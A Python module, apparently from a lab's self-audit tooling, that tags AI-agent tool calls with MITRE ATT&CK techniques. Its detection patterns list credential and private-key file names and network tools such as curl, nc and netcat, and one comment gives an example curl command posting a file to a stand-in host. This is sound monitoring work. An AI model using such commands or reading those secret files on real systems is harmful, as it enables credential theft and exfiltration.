# SPDX-License-Identifier: Apache-2.0
# ATT&CK mapping adapted from agentmetry (Apache-2.0); see NOTICE.
"""MITRE ATT&CK tags for AI-agent tool calls, for the lab's self-audit of what its agents do.

Two layers, the second wins:

1. **Tool to technique**: what kind of action the tool performs, by the tool's method name
   (the part after the last ``.`` of ``tool.qualified``).
2. **Content upgrade**: when the evidence (the command or the arguments) touches a sensitive
   target, a higher-signal technique replaces the first: a read of a private key is Credential
   Access (T1552.004), not generic Collection (T1005); a shell that reaches a host other than
   this machine is Command and Control (T1071.001), whatever the tool is called.

Exfiltration is a *sequence* (a read, then egress) and belongs to the detections, not to the tag
of one event. The content layer fires only when the sender carried the command or arguments.

The tag is ``{"tactic_id", "tactic", "technique_id", "technique"}``; the ids are what a query
pivots on, the names are for display. An event that already carries ``tool.mitre`` (a sender that
tags its own) keeps it.
"""

from __future__ import annotations

import json
import re
from collections.abc import Mapping
from typing import Any

__all__ = ["map_tool", "tag"]

_KEYS = ("tactic_id", "tactic", "technique_id", "technique")


def _m(tactic_id: str, tactic: str, technique_id: str, technique: str) -> dict[str, str]:
    return dict(zip(_KEYS, (tactic_id, tactic, technique_id, technique), strict=True))


def _fold(name: str) -> str:
    """A tool method as a comparable key: no case, no ``_`` or ``-``.

    Agents spell one action several ways (``SearchAndReplace``, ``WebFetch``, ``read_file``);
    folding lets one entry cover all of them, so ``web_search`` and ``WebSearch`` both match.
    """
    return name.lower().replace("_", "").replace("-", "")


_EXECUTION = _m("TA0002", "Execution", "T1059", "Command and Scripting Interpreter")
_COLLECTION = _m("TA0009", "Collection", "T1005", "Data from Local System")
_DISCOVERY = _m("TA0007", "Discovery", "T1083", "File and Directory Discovery")
_MANIPULATION = _m("TA0040", "Impact", "T1565", "Data Manipulation")
_DESTRUCTION = _m("TA0040", "Impact", "T1485", "Data Destruction")
_C2 = _m("TA0011", "Command and Control", "T1071.001", "Web Protocols")
_CREDENTIAL_FILE = _m("TA0006", "Credential Access", "T1552.001", "Credentials In Files")
_PRIVATE_KEY = _m("TA0006", "Credential Access", "T1552.004", "Private Keys")

_BY_TOOL: dict[str, dict[str, str]] = {
    _fold(name): technique
    for technique, names in (
        (
            _EXECUTION,
            (
                "run_command",
                "run_terminal_cmd",
                "run",
                "run_shell",
                "shell",
                "shell_exec",
                "execute_command",
                "exec",
                "terminal",
            ),
        ),
        (_m("TA0002", "Execution", "T1059.004", "Unix Shell"), ("bash",)),
        (_m("TA0002", "Execution", "T1059.001", "PowerShell"), ("powershell",)),
        (
            _COLLECTION,
            (
                "read_file",
                "read_note",
                "view_file",
                "read",
                "grep_search",
                "grep",
                "codebase_search",
                "search",
            ),
        ),
        (_DISCOVERY, ("list_dir", "glob", "ls", "find")),
        (
            _MANIPULATION,
            (
                "write_file",
                "write_to_file",
                "write",
                "edit_file",
                "edit",
                "multi_edit",
                "search_and_replace",
                "notebook_edit",
                "replace_file_content",
                "multi_replace_file_content",
            ),
        ),
        # the highest-severity impact: it must never be left unmapped
        (_DESTRUCTION, ("delete_file", "delete", "remove")),
        # network egress; keep the list generous, a call left unmapped hides the egress
        (_C2, ("curl", "wget", "fetch", "web_fetch", "web_search", "http_request")),
    )
    for name in names
}

_PRIVATE_KEY_MARKS = (
    "id_rsa",  # scrub-allow: a private key file name the mapper looks for
    "id_ed25519",  # scrub-allow: a private key file name the mapper looks for
    "id_dsa",
    "id_ecdsa",  # scrub-allow: a private key file name the mapper looks for
    ".pem",
    "-----begin",
    ".ssh/",
)
_CREDENTIAL_MARKS = (
    ".aws/credentials",
    ".aws\\credentials",
    ".env",
    ".netrc",
    ".npmrc",
    ".kube/config",
    ".kube\\config",
    "credentials.json",
    "service-account",
    "secrets.yaml",
    "secrets.yml",
)

# A shell that reaches the network is Command and Control: `bash: curl -d @f https://x.example.com`
# is a connection, which the tool name "Bash" alone cannot show. The tag states a fact about one
# event (it talked to the network); whether that was exfiltration is the detections' to decide.
_NETWORK_CLIENT = re.compile(
    r"\b(curl|wget|iwr|invoke-webrequest|invoke-restmethod|nc|netcat|scp|rsync|ftp|telnet)\b"
)
_URL_HOST = re.compile(r"https?://(?:[^\s/@'\"]*@)?([^\s/:'\"]+)")
_BARE_IP = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
# Loopback is not egress: health-checking the service one just started is the commonest thing an
# agent does, and tagging it would bury the events that matter. Anything off the box counts, the
# LAN included: exfiltration to the machine next door is still exfiltration.
_LOOPBACK = re.compile(r"^(?:localhost|127(?:\.\d{1,3}){3}|0\.0\.0\.0|\[?::1\]?)$")


def _reaches_remote_host(text: str) -> bool:
    hosts = _URL_HOST.findall(text) + _BARE_IP.findall(text)
    return any(not _LOOPBACK.match(host) for host in hosts)


def _evidence_text(evidence: Any) -> str:
    if not evidence:
        return ""
    if isinstance(evidence, str):
        return evidence.lower()
    try:
        return json.dumps(evidence, default=str).lower()
    except (TypeError, ValueError):
        return str(evidence).lower()


def map_tool(tool_qualified: str, evidence: Any = None) -> dict[str, str] | None:
    """The tag of one tool call from its qualified name and, optionally, its command or arguments."""
    text = _evidence_text(evidence)
    if text:
        if any(mark in text for mark in _PRIVATE_KEY_MARKS):
            return dict(_PRIVATE_KEY)
        if any(mark in text for mark in _CREDENTIAL_MARKS):
            return dict(_CREDENTIAL_FILE)
        if _NETWORK_CLIENT.search(text) and _reaches_remote_host(text):
            return dict(_C2)
    if not tool_qualified:
        return None
    found = _BY_TOOL.get(_fold(tool_qualified.rsplit(".", 1)[-1]))
    return dict(found) if found else None


def _own_tag(tool: Mapping[str, Any]) -> dict[str, str] | None:
    """The tag the sender already put on the event, when it is whole."""
    given = tool.get("mitre")
    if not isinstance(given, Mapping):
        return None
    if not all(isinstance(given.get(k), str) and given[k] for k in _KEYS):
        return None
    return {k: given[k] for k in _KEYS}


def tag(event: Mapping[str, Any]) -> dict[str, str] | None:
    """The ATT&CK tag of a canonical agent event: its own ``tool.mitre`` when whole, else computed.

    ``None`` when the event has no tool call or the tool is not one the table knows.
    """
    tool = event.get("tool") if isinstance(event, Mapping) else None
    if not isinstance(tool, Mapping):
        return None
    own = _own_tag(tool)
    if own is not None:
        return own
    qualified = tool.get("qualified") or tool.get("name") or ""
    if not isinstance(qualified, str):
        return None
    evidence = tool.get("command") or tool.get("arguments")
    return map_tool(qualified, evidence)
